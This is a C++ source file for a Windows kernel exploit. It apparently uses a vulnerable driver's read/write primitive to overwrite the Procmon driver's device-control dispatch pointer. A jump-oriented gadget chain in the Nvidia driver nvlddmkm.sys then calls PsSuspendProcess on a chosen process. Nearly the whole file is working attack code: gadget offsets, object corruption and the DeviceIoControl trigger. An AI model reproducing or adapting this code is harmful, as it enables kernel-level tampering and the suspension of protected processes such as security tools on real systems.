#include "jop.h"

//idk how to write this function this was ai sorry
UINT64 deviceObjectFromHandle(HANDLE hDevice, VulnerableDriver& driver) {
    auto NtQuerySysInfo = (pNtQuerySystemInformation)GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtQuerySystemInformation");
    if (!NtQuerySysInfo) return 0;

    ULONG size = 0x10000, returnLength;
    auto handleInfo = (SH_INFORMATION*)malloc(size);

    while (NtQuerySysInfo(16, handleInfo, size, &returnLength) == (NTSTATUS)0xC0000004) {
        handleInfo = (SH_INFORMATION*)realloc(handleInfo, size = returnLength);
    }

    DWORD pid = GetCurrentProcessId();
    UINT64 fileObjectAddr = 0, deviceObjectAddr = 0;

    for (ULONG i = 0; i < handleInfo->NumberOfHandles; i++) {
        if (handleInfo->Handles[i].UniqueProcessId == pid && (HANDLE)handleInfo->Handles[i].HandleValue == hDevice) {
            fileObjectAddr = (UINT64)handleInfo->Handles[i].Object;
            break;
        }
    }

    free(handleInfo);
    if (fileObjectAddr) driver.Read(&deviceObjectAddr, fileObjectAddr + 0x8, 8);
    return deviceObjectAddr;
}

// i wrote theese tho

void startjop(VulnerableDriver& driver, const kerneloffsets& offsets, UINT64 targetEProcess,
    UINT64 nvBase, UINT64 ntosBase, UINT64 deviceObject, UINT64 ioctlSlotAddr, HANDLE hDevice) {

    UINT64 fakeObject = deviceObject + 0x100; //move 100 forward so i can call this twice without curropting everything

    //set up entire table
    driver.Write(deviceObject + 0x20, nvBase + 0x1003F8); //  mov rax, qword [rcx+0x68] ; mov rcx, rax ; jmp qword [rax+0x50]  - now we control rax and rcx.
    driver.Write(deviceObject + 0x68, fakeObject);        // base object of our exploit.
    //debugging easier idk
    printf("device object: %llx, fakeobject: %llx\n", deviceObject, fakeObject);
   

    driver.Write(fakeObject + 0x50, nvBase + 0x2C7902);   // mov rdx, qword [rcx+0x3A0] ; mov ecx,  [rcx+0x3A8] ; jmp qword [rax+0x398] 
    driver.Write(fakeObject + 0x3A0, targetEProcess);     // set rdx to eprocesses, so this argument is passed down into suspendprocess later. 
    driver.Write(fakeObject + 0x398, nvBase + 0x7F6E2B);  // mov rcx, rdx ; jmp qword [rax+0x58]
    driver.Write(fakeObject + 0x58, ntosBase + offsets.PsSuspendProcess); // Target API

    // pivot gadget
    

    driver.Write(ioctlSlotAddr, nvBase + 0xFB6F); //jmp qword [rcx+0x20]

    printf("first jump at: %llx\n", ioctlSlotAddr);
    printf("ensure deviceobj is set: %llx + 20", deviceObject);

    printf(" last write, running load\n");
    DWORD bytesRet; UINT64 buf = 0; OVERLAPPED ov = { 0 };

    DeviceIoControl(hDevice, 0x222000, &buf, 8, &buf, 8, &bytesRet, &ov);
}


void setupjop(VulnerableDriver& driver, const kerneloffsets& offsets, UINT64 targetEProcess) {
    UINT64 nvBase = getkrnlbase(driver, offsets, "nvlddmkm.sys");
    UINT64 ntosBase = offsets.NTOSKRNLbase;

    HANDLE hDevice = CreateFileA("\\\\.\\GLOBALROOT\\Device\\ProcmonDebugLogger",
        GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, FILE_FLAG_OVERLAPPED, NULL);

    if (hDevice == INVALID_HANDLE_VALUE) {
        printf("Cannot create irp to procmon\n");
        return;
    }
    else if (!nvBase) {
        printf("Nvidia driver nvlddmkm.sys not started \n");
        return;
    }

    UINT64 deviceObject = deviceObjectFromHandle(hDevice, driver);
    UINT64 driverObject = 0;
    if (deviceObject) driver.Read(&driverObject, deviceObject + 0x8, 8);

    printf("[+] about to send payload. nvidia base: %llx\n [+] driver object: %llx\n", nvBase, driverObject);

   

    if (driverObject) {
        UINT64 ioctlSlotAddr = driverObject + 0x70 + (0x0E * 8); // IRP_MJ_DEVICE_CONTROL
        printf("ioctlslotaddress we are overwriding: %llx\n", ioctlSlotAddr);

        startjop(driver, offsets, targetEProcess, nvBase, ntosBase, deviceObject, ioctlSlotAddr, hDevice);
    }
    return;
}